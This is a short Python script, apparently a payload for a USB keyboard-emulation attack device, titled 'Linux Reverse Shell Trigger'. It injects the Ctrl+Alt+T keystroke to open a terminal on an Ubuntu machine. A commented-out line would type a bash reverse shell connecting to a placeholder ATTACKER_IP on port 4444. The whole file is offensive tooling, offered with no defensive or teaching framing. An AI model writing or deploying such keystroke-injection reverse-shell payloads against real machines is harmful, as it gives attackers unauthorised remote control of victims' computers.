"""Linux Reverse Shell Trigger"""
import hid_emulation as hid


def run():
    k = hid.HIDKeyboard()

    # Open terminal (Ctrl+Alt+T for Ubuntu/Gnome)
    k.combo(hid.KEYCODES["CTRL"], hid.KEYCODES["ALT"], hid.KEYCODES["T"])
    # NOTE: Actual reverse shell setup would go here
    # k.type_string("bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\n")
